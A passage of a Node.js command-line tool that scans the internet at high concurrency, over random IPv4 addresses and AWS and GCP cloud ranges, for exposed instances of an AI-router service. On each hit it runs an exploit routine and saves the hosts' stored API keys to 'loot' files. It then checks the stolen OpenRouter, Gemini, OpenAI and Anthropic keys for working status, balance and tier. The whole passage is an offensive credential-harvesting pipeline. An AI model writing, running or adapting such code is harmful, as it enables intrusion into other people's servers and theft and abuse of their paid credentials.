    if (rk.kind === 'openrouter') chk = await checkOpenRouter(rk.key);
    else if (rk.kind === 'gemini') chk = await checkGemini(rk.key);
    else if (rk.kind === 'openai') chk = await checkOpenAI(rk.key);
    else if (rk.kind === 'anthropic') chk = await checkAnthropic(rk.key);
    const entry = { origin: rec.origin, kind: rk.kind, name: rk.name, key: rk.key, ...chk, ts: new Date().toISOString() };
    out.push(entry);
    const good = entry.status === 200 || entry.working;
    if (good) {
      const extra = rk.kind === 'openrouter' ? ` balance=${entry.limitRemaining ?? 'inf'}` : ` tier=${entry.tier}`;
      log(`[RAW ${rk.kind}] ${rec.origin} [${rk.name || ''}] ${entry.status}${extra}`);
    }
  }
  return out;
}

// ---------------- scan ----------------
function parseCidrs(specs) {
  const out = [];
  for (let s of specs) {
    s = s.trim(); if (!s || s.startsWith('#')) continue;
    if (!s.includes('/')) { out.push(s); continue; }
    const [ip, b] = s.split('/'); const bits = parseInt(b, 10);
    const p = ip.split('.').map(Number);
    const base = ((p[0] << 24) | (p[1] << 16) | (p[2] << 8) | p[3]) >>> 0;
    const mask = bits === 0 ? 0 : (~0 << (32 - bits)) >>> 0;
    const start = (base & mask) >>> 0, size = bits === 0 ? 4294967296 : Math.pow(2, 32 - bits);
    for (let i = 0; i < size; i++) { const n = (start + i) >>> 0; out.push(`${(n >>> 24) & 255}.${(n >>> 16) & 255}.${(n >>> 8) & 255}.${n & 255}`); }
  }
  return out;
}
function checkHttp(ip, port, timeout) {
  return new Promise((resolve) => {
    let done = false; const sock = net.connect({ host: ip, port });
    const finish = (v) => { if (!done) { done = true; try { sock.destroy(); } catch {} resolve(v); } };
    sock.setTimeout(timeout, () => finish(null));
    sock.on('error', () => finish(null));
    // minimal HTTP/1.0 request (server closes after response, ~60 bytes on wire)
    sock.on('connect', () => sock.write(`GET /api/version HTTP/1.0\r\nHost: ${ip}\r\n\r\n`));
    let buf = '';
    sock.on('data', (c) => {
      buf += c.toString('utf8');
      if (buf.includes('currentVersion') || buf.includes('latestVersion')) return finish(ip);
      if (buf.length > 4096) return finish(null);
      const sep = buf.indexOf('\r\n\r\n');
      if (sep > 0) {
        const statusLine = buf.slice(0, buf.indexOf('\r\n'));
        if (!/ 200 /.test(statusLine)) return finish(null);
        // non-json body on a first chunk -> bail early (saves bytes on reverse-proxy ports)
        if (buf.length > sep + 16 && !buf.slice(sep + 4).trimStart().startsWith('{')) return finish(null);
      } else if (buf.length > 400) return finish(null);
    });
    sock.on('end', () => finish(buf.includes('currentVersion') || buf.includes('latestVersion') ? ip : null));
    sock.on('close', () => finish(null));
  });
}
async function processHit(ip, port, VERIFY) {
  const origin = `http://${ip}:${port}`;
  const info = await identify(origin);
  if (!info.router) return null;
  log(`[HIT] ${origin} v${info.version}`);
  append('hits.jsonl', { origin, version: info.version, ts: Date.now() });
  const p = await probe(origin, info.version);
  const rec = await exploit(origin, info.version, p.previewModeId);
  rec.open = !!p.open;
  if (p.legacyHeader) rec.legacyHeader = p.legacyHeader;
  if (VERIFY) {
    if (rec._conns?.length) {
      try { rec.providerTiers = await fetchHostTiers(origin, p.previewModeId, rec._conns); } catch {}
      delete rec._conns;
    }
    rec.verified = await verifyHostKeys(origin, rec.keys?.keys || [], rec.providers || {});
    for (const v of rec.verified) append('working_keys.jsonl', v);
    const raw = await checkRawKeys(rec);
    for (const r of raw) append('raw_keys.jsonl', r);
  } else delete rec._conns;
  append('loot.jsonl', rec);
  log(`[LOOT] ${origin} v${info.version} id=${p.previewModeId || (p.open ? 'OPEN' : '-')} keys=${rec.keys?.keys?.length ?? '?'} conns=${rec.counts?.connections ?? '?'}${rec.verified ? ' working=' + rec.verified.length : ''}`);
  return rec;
}
async function cmdScan() {
  const port = parseInt(argVal('--port', '20128'), 10);
  const ports = (argVal('--ports', String(port)) || '').split(',').map(x => parseInt(x, 10)).filter(Boolean);
  const conc = parseInt(argVal('--conc', '3000'), 10);
  const timeout = parseInt(argVal('--timeout', '600'), 10);
  const seed = parseInt(argVal('--seed', '1337'), 10) || 1337;
  const VERIFY = !has('--no-verify');
  const EXPLOIT = !has('--no-exploit');
  // block-based lazy scanning: no giant IP arrays (RAM ~100-200MB instead of 1-2GB)
  let spec = [];
  const cidr = argVal('--cidr', ''); if (cidr) spec.push(...cidr.split(','));
  const scriptDir = path.dirname(new URL(import.meta.url).pathname.replace(/^\/([A-Za-z]:)/, '$1'));
  for (const f0 of [argVal('--ranges', 'ranges.txt')]) { if (!f0 || f0 === 'none') continue; const f = fs.existsSync(f0) ? f0 : path.join(scriptDir, f0); if (f && fs.existsSync(f)) for (const l of fs.readFileSync(f, 'utf8').split(/\r?\n/)) { const x = l.replace(/#.*/, '').trim(); if (x) spec.push(x); } }
  let blocks = shuffleBlocks(spec.filter(s => !s.startsWith('#')).map(s => { if (!s.includes('/')) s += '/32'; try { return cidrBlock(s); } catch { return null; } }).filter(Boolean), seed);
  const SHARDS = Math.max(1, parseInt(argVal('--shards', '1'), 10) || 1);
  const SHARD = Math.max(0, parseInt(argVal('--shard', '0'), 10) || 0);
  if (SHARDS > 1) blocks = blocks.filter((_, i) => i % SHARDS === SHARD);
  const total = blocks.reduce((n, b) => n + b.size, 0);
  const randomN = parseInt(argVal('--random', '0'), 10) || 0;
  const stateFile = path.join(OUT, 'state.json');
  let state = { seed, port, blockIdx: 0, blockOff: 0, randCounter: 0, scanned: 0, hits: 0 };
  if (has('--resume') && fs.existsSync(stateFile)) { try { const s = JSON.parse(fs.readFileSync(stateFile, 'utf8')); if (s.seed === seed) state = { ...state, ...s }; } catch {} }
  // --start N: skip N ips across shuffled blocks (compat with old ip-index resume)
  if (has('--start') && !has('--resume')) {
    let skip = parseInt(argVal('--start', '0'), 10) || 0; let bi = 0, off = 0;
    while (bi < blocks.length && skip > 0) { if (skip >= blocks[bi].size) { skip -= blocks[bi].size; bi++; } else { off = skip; skip = 0; } }
    state.blockIdx = bi; state.blockOff = off;
  }
  const ports5 = [8080, 3000, 20129, 80];
  const doneOrigins = new Set(readLines('loot.jsonl').map(r => r.origin));
  log(`scanning blocks=${blocks.length} ips=${total} random=${randomN} conc=${conc} timeout=${timeout} seed=${seed} verify=${VERIFY} known=${doneOrigins.size}`);
  function nextTargetSync() {
    if (randomN > 0) { // deterministic random IPv4 stream (lazy, no array)
      const c = state.randCounter++;
      let rs = (seed ^ ((c + 1) * 2654435761)) >>> 0;
      const bad = (n) => { const a2 = (n >>> 24) & 255, b2 = (n >>> 16) & 255; return a2 === 10 || a2 === 127 || a2 === 0 || a2 >= 224 || (a2 === 172 && b2 >= 16 && b2 <= 31) || (a2 === 192 && b2 === 168) || (a2 === 169 && b2 === 254) || (a2 === 100 && b2 >= 64 && b2 <= 127); };
      let n2 = rs, g = 0; while (bad(n2) && g++ < 1000) { rs = (rs * 1664525 + 1013904223) >>> 0; n2 = rs; }
      return { ip: intToIp(n2), port: ports[0] };
    }
    while (state.blockIdx < blocks.length) {
      const bk = blocks[state.blockIdx];
      if (state.blockOff < bk.size) { const ip = intToIp((bk.base + state.blockOff) >>> 0); state.blockOff++; return { ip, port: ports[0] }; }
      state.blockIdx++; state.blockOff = 0;
    }
    return null;
  }
  let idx = 0, scanned = 0, hits = 0, active = 0, t0 = Date.now();
  const limit = randomN > 0 ? randomN : total;
  async function worker() {
    while (true) {
      let t;
      for (;;) {
        if (randomN > 0) { if (state.randCounter >= randomN) return; }
        else if (state.blockIdx >= blocks.length) return;
        t = nextTargetSync(); if (!t) return;
        if (!doneOrigins.has(`http://${t.ip}:${t.port}`)) break;
      }
      const hit = await checkHttp(t.ip, t.port, timeout);
      scanned++; state.scanned++;
      if (hit) {
        const origin = `http://${hit}:${t.port}`;
        if (!doneOrigins.has(origin)) {
          doneOrigins.add(origin); hits++; state.hits++;
          active++; processHit(hit, t.port, VERIFY).finally(() => active--).catch(e => log('[err]', hit, e.message));
        }
      }
      if (scanned % 50000 === 0) {
        const el = (Date.now() - t0) / 1000;
        log(`[progress] scanned=${scanned}/${limit} hits=${hits} ${(scanned / el).toFixed(0)} ips/s mem=${Math.round(process.memoryUsage().rss / 1048576)}MB`);
        fs.writeFileSync(stateFile, JSON.stringify(state));
      }
    }
  }
  await Promise.all(Array.from({ length: conc }, worker));
  for (let i = 0; i < 300 && active > 0; i++) await new Promise(r => setTimeout(r, 1000));
  fs.writeFileSync(stateFile, JSON.stringify({ ...state, done: true }));
  log(`done: scanned=${scanned} hits=${hits} in ${((Date.now() - t0) / 1000).toFixed(1)}s`);
}
async function cmdCheck() {
  const origins = rest.filter(a => !a.startsWith('--') && !['check'].includes(a)).map(o => /^https?:\/\//.test(o) ? o.replace(/\/+$/, '') : 'http://' + o.replace(/\/+$/, ''));
  const VERIFY = !has('--no-verify');
  for (const origin of origins) { try { await processHit(origin.replace(/^https?:\/\//, '').replace(/:\d+$/, ''), parseInt((origin.match(/:(\d+)$/) || [])[1] || '20128', 10), VERIFY); } catch (e) { log('[err]', origin, e.message); } }
}
async function cmdReverify() {
  const from = argVal('--from', '');
  let loot;
  if (from && fs.existsSync(from)) loot = fs.readFileSync(from, 'utf8').split(/\r?\n/).filter(Boolean).map(l => { try { return JSON.parse(l); } catch { return null; } }).filter(Boolean);
  else loot = readLines('loot.jsonl');
  const seen = new Set();
  for (const r of loot) {
    if (seen.has(r.origin)) continue; seen.add(r.origin);
    try {
      const p = await probe(r.origin, r.version);
      const fresh = await exploit(r.origin, r.version, p.previewModeId || r.previewModeId);
      fresh.open = !!p.open;
      if (fresh._conns?.length) { try { fresh.providerTiers = await fetchHostTiers(r.origin, fresh.previewModeId || r.previewModeId, fresh._conns); } catch {} delete fresh._conns; }
      fresh.verified = await verifyHostKeys(r.origin, fresh.keys?.keys || [], fresh.providers || {});
      for (const v of fresh.verified) append('working_keys.jsonl', v);
      const raw = await checkRawKeys(fresh);
      for (const x of raw) append('raw_keys.jsonl', x);
      append('loot.jsonl', fresh);
      log(`[REVERIFY] ${r.origin} v${fresh.version} keys=${fresh.keys?.keys?.length ?? '?'} working=${fresh.verified.length}`);
    } catch (e) { log('[reverify err]', r.origin, e.message); }
  }
}
function cmdImport() {
  const from = path.resolve(argVal('--from', '../loot.jsonl'));
  const dbFrom = path.resolve(argVal('--db-from', '../db'));
  const lines = fs.existsSync(from) ? fs.readFileSync(from, 'utf8').split(/\r?\n/).filter(Boolean).map(l => { try { return JSON.parse(l); } catch { return null; } }).filter(Boolean) : [];
  const existing = new Set(readLines('loot.jsonl').map(r => r.origin));
  let added = 0;
  for (const r of lines) {
    if (existing.has(r.origin)) continue;
    existing.add(r.origin); added++;
    if (r._conns) delete r._conns;
    append('loot.jsonl', r);
    const ip = r.origin.replace(/^https?:\/\//, '').replace(/[^\d.]/g, '_');
    const src = path.join(dbFrom, ip + '.json');
    if (fs.existsSync(src)) { try { fs.copyFileSync(src, path.join(DB_DIR, ip + '.json')); } catch {} }
  }
  log(`imported ${added} hosts from ${from}`);
}
function cmdKeys() {
  const w = readLines('working_keys.jsonl');
  const byOrigin = new Map();
  for (const x of w) {
    if (!byOrigin.has(x.origin)) byOrigin.set(x.origin, new Map());
    const m = byOrigin.get(x.origin); const key = x.key;
    const cur = m.get(key) || { key, name: x.keyName || x.name, families: {} };
    if (x.family) cur.families[x.family] = x.model;
    m.set(key, cur);
  }
  const raw = readLines('raw_keys.jsonl');
  for (const x of byOrigin) {
    for (const [k, v] of x[1]) console.log(`${x[0]}  ${k}  [${v.name || ''}]  ${Object.entries(v.families).map(([f, m]) => f + '=' + m).join(' | ')}`);
  }
  const goodRaw = raw.filter(r => r.status === 200 || r.working || r.tier === 'Free / no credits');
  if (goodRaw.length) { console.log('--- raw keys ---'); for (const r of goodRaw) console.log(`${r.kind} ${r.origin} ${r.name || ''} status=${r.status} ${r.kind === 'openrouter' ? 'balance=' + r.limitRemaining : 'tier=' + r.tier}`); }
}
async function cmdTiers() {
  const raw = readLines('raw_keys.jsonl');
  for (const r of raw) if (r.kind === 'gemini' || r.kind === 'openai' || r.kind === 'anthropic') console.log(`${r.kind.padEnd(9)} ${r.origin.padEnd(28)} ${String(r.name || '').slice(0, 24).padEnd(24)} status=${r.status} tier=${r.tier || '-'}${r.error ? ' err=' + r.error : ''}`);
}

// ---------------- 5-tier endless stock scheduler ----------------
function ipToInt(ip) { return ip.split('.').reduce((a, b) => ((a << 8) + parseInt(b, 10)) >>> 0, 0) >>> 0; }
function intToIp(n) { return `${(n >>> 24) & 255}.${(n >>> 16) & 255}.${(n >>> 8) & 255}.${n & 255}`; }
function cidrBlock(c) {
  const [ip, b] = c.split('/'); const bits = b ? parseInt(b, 10) : 32;
  const mask = bits === 0 ? 0 : (~0 << (32 - bits)) >>> 0;
  const base = (ipToInt(ip) & mask) >>> 0;
  const size = bits === 0 ? 4294967296 : Math.pow(2, 32 - bits);
  return { base, size: Math.min(size, 4294967296 - base) };
}
function shuffleBlocks(arr, seed) { let s = seed >>> 0; const rnd = () => { s = (s * 1664525 + 1013904223) >>> 0; return s / 4294967296; }; for (let i = arr.length - 1; i > 0; i--) { const j = Math.floor(rnd() * (i + 1)); [arr[i], arr[j]] = [arr[j], arr[i]]; } return arr; }
function tier1Blocks() {
  const ips = new Set();
  for (const f of [path.join(OUT, 'loot.jsonl'), path.join(OUT, 'hits.jsonl'), path.join(OUT, '..', 'loot.jsonl'), path.join(OUT, '..', 'hits.jsonl'), path.join(OUT, '..', '..', 'loot.jsonl'), path.join(OUT, '..', 'out', 'loot.jsonl'), path.join(OUT, '..', 'out_extra', 'loot.jsonl')]) {
    try { for (const l of fs.readFileSync(f, 'utf8').split(/\r?\n/).filter(Boolean)) { const o = JSON.parse(l); const ip = (o.origin || '').replace(/^https?:\/\//, '').replace(/:\d+$/, ''); if (/^\d+\.\d+\.\d+\.\d+$/.test(ip)) ips.add(ip); } } catch {}
  }
  const blocks = new Map();
  for (const ip of ips) { const base = (ipToInt(ip) & 0xffffff00) >>> 0; blocks.set(base, { base, size: 256 }); }
  // also /24 of current discovered neighbours in hits of hunter outputs
  return shuffleBlocks([...blocks.values()], 111);
}
function tier2Blocks() {
  const blocks = [];
  const scriptDir = path.dirname(new URL(import.meta.url).pathname.replace(/^\/([A-Za-z]:)/, '$1'));
  for (const fn of ['ranges.txt', 'ranges_extra.txt']) {
    const f = fs.existsSync(fn) ? fn : path.join(scriptDir, fn);
    if (!fs.existsSync(f)) continue;
    for (let l of fs.readFileSync(f, 'utf8').split(/\r?\n/)) { l = l.replace(/#.*/, '').trim(); if (!l) continue; if (!l.includes('/')) l += '/32'; try { blocks.push(cidrBlock(l)); } catch {} }
  }
  return shuffleBlocks(blocks, 222);
}
async function tier3Blocks(l) {
  const cache = path.join(OUT, 'cloud_blocks.json');
  let blocks = [];
  if (fs.existsSync(cache)) { try { blocks = JSON.parse(fs.readFileSync(cache, 'utf8')); } catch {} }
  if (!blocks.length) {
    const set = new Set();
    try { const r = await jfetch('https://ip-ranges.amazonaws.com/ip-ranges.json', {}, 40000); if (r.status === 200) for (const p of (r.body.prefixes || [])) if (p.ip_prefix) set.add(p.ip_prefix); } catch (e) { l('aws feed fail', e.message); }
    try { const r = await jfetch('https://www.gstatic.com/ipranges/cloud.json', {}, 40000); if (r.status === 200) for (const p of (r.body.prefixes || [])) if (p.ipv4Prefix) set.add(p.ipv4Prefix); } catch (e) { l('gcp feed fail', e.message); }
    for (const c of set) { try { blocks.push(cidrBlock(c)); } catch {} }
    try { fs.writeFileSync(cache, JSON.stringify(blocks)); } catch {}
  }
  return shuffleBlocks(blocks, 333);
}
function randomTarget(seed, counter) {
  let rs = (seed ^ ((counter + 1) * 2654435761)) >>> 0;
  const bad = (n) => { const a = (n >>> 24) & 255, b = (n >>> 16) & 255; return a === 10 || a === 127 || a === 0 || a >= 224 || (a === 172 && b >= 16 && b <= 31) || (a === 192 && b === 168) || (a === 169 && b === 254) || (a === 100 && b >= 64 && b <= 127); };
  let n = rs, guard = 0; while (bad(n) && guard++ < 1000) { rs = (rs * 1664525 + 1013904223) >>> 0; n = rs; }
  return intToIp(n);
}
async function cmdStock() {
  const conc = parseInt(argVal('--conc', '2500'), 10);
  const timeout = parseInt(argVal('--timeout', '700'), 10);
  const VERIFY = !has('--no-verify');
  const startTier = Math.max(1, Math.min(5, parseInt(argVal('--tier', '1'), 10) || 1));
  const shard = parseInt(argVal('--shard', '0'), 10) || 0;
  const stateFile = path.join(OUT, 'stock_state.json');
  let st = { tier: startTier, shard, scanned: 0, hits: 0, t1: { idx: 0, off: 0 }, t2: { idx: 0, off: 0 }, t3: { idx: 0, off: 0 }, t4: { counter: 0 }, t5: { counter: 0 } };
  if (has('--resume') && fs.existsSync(stateFile)) { try { st = { ...st, ...JSON.parse(fs.readFileSync(stateFile, 'utf8')) }; } catch {} }
  const blocks = { 1: null, 2: null, 3: null };
  const ports5 = [8080, 3000, 20129, 80];
  async function ensureTier() {
    if (st.tier === 1 && !blocks[1]) { blocks[1] = tier1Blocks(); log(`[stock] tier1 blocks=${blocks[1].length} (/24 around known hits)`); if (!blocks[1].length) st.tier = 2; }
    if (st.tier === 2 && !blocks[2]) { blocks[2] = tier2Blocks(); log(`[stock] tier2 blocks=${blocks[2].length} (VPS ranges)`); if (!blocks[2].length) st.tier = 3; }
    if (st.tier === 3 && !blocks[3]) { blocks[3] = await tier3Blocks(log); log(`[stock] tier3 blocks=${blocks[3].length} (AWS+GCP cloud ranges)`); if (!blocks[3].length) st.tier = 4; }
  }
  function nextTargetSync() {
    if (st.tier <= 3) {
      const bl = blocks[st.tier];
      if (!bl) return null;
      const cur = st['t' + st.tier];
      while (cur.idx < bl.length) {
        const b = bl[cur.idx];
        if (cur.off < b.size) { const ip = intToIp((b.base + cur.off) >>> 0); cur.off++; return { ip, port: 20128, tier: st.tier }; }
        cur.idx++; cur.off = 0;
      }
      log(`[stock] tier ${st.tier} exhausted (${bl.length} blocks)`);
      st.tier++; blocks[st.tier] = null;
      return null;
    }
    if (st.tier === 4) return { ip: randomTarget(4444 + (st.shard || 0) * 7919, st.t4.counter++), port: 20128, tier: 4 };
    const c = st.t5.counter++;
    return { ip: randomTarget(5555 + (st.shard || 0) * 7919, c), port: ports5[c % ports5.length], tier: 5 };
  }
  async function nextTargetAsync() {
    for (;;) {
      if (st.tier <= 3 && blocks[st.tier]) { const t = nextTargetSync(); if (t) return t; continue; }
      await ensureTier();
      const t = nextTargetSync();
      if (t) return t;
    }
  }
  const doneOrigins = new Set(readLines('loot.jsonl').map(r => r.origin));
  // count stock estimate
  log(`[stock] starting tier=${st.tier} scanned=${st.scanned} hits=${st.hits} conc=${conc}`);
  let active = 0, t0 = Date.now(), localScanned = 0, localHits = 0, lastSave = Date.now();
  async function worker() {
    while (true) {
      let t;
      // skip already-known origins without touching the network
      for (;;) { t = await nextTargetAsync(); if (!doneOrigins.has(`http://${t.ip}:${t.port}`)) break; }
      const hit = await checkHttp(t.ip, t.port, timeout);
      localScanned++; st.scanned++;
      if (hit) {
        const origin = `http://${hit}:${t.port}`;
        if (!doneOrigins.has(origin)) {
          doneOrigins.add(origin); localHits++; st.hits++;
          active++; processHit(hit, t.port, VERIFY).finally(() => active--).catch(e => log('[err]', hit, e.message));
        }
      }
      if (localScanned % 50000 === 0) {
        const el = (Date.now() - t0) / 1000;
        log(`[stock] tier=${st.tier} scanned=${st.scanned} hits=${st.hits} ${(localScanned / el).toFixed(0)} ips/s t4=${st.t4.counter} t5=${st.t5.counter}`);
        fs.writeFileSync(stateFile, JSON.stringify(st));
      }
    }
  }
  await Promise.all(Array.from({ length: conc }, worker));
}
// dummy sync hook used by nextTarget when a tier block list is already loaded
function ensureSync() {}

(async () => {
  if (cmd === 'scan') await cmdScan();
  else if (cmd === 'stock') await cmdStock();
  else if (cmd === 'check') await cmdCheck();
  else if (cmd === 'reverify') await cmdReverify();
  else if (cmd === 'import') cmdImport();
  else if (cmd === 'keys') cmdKeys();
  else if (cmd === 'tiers') await cmdTiers();
  else console.log('usage: node 9rhunt.mjs [scan|check|reverify|import|keys|tiers] ... (see README.md)');
})();
